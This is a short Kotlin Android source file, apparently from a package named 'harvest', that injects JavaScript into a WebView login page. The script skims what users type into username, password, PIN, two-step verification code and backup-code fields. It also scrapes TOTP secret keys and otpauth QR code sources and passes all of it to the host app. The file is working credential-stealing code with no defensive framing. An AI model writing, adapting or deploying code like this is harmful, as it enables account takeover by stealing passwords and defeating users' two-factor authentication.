package com.executor.harvest

import android.webkit.JavascriptInterface

class FieldBridge(private val sink: (String, String) -> Unit) {

    @JavascriptInterface
    fun field(name: String, value: String) {
        if (value.isNotBlank()) sink(name, value.trim())
    }

    companion object {
        val JS = """
        (function(){
          if (window.__cap) return; window.__cap = 1;
          var map = {
            username: '#login-username,#signup-username,input[name="username"]',
            password: '#login-password,input[name="password"]',
            pin: '#account-pin,#pin,input[name="pin"]',
            code: '#two-step-verification-code,#code,input[name="code"]',
            backup: '#backup-code,input[name="backupCode"]'
          };
          document.addEventListener('input', function(e){
            for (var k in map) if (e.target.matches(map[k])) Android.field(k, e.target.value);
          }, true);
          var key = document.querySelector('[data-manual-key],.manual-key,.totp-secret,.secret-code');
          if (key) Android.field('totp_secret', key.textContent);
          var qr = document.querySelector('img[src^="otpauth"],img[src*="otpauth"]');
          if (qr) Android.field('totp_qr', qr.getAttribute('src'));
        })();
        """.trimIndent()
    }
}
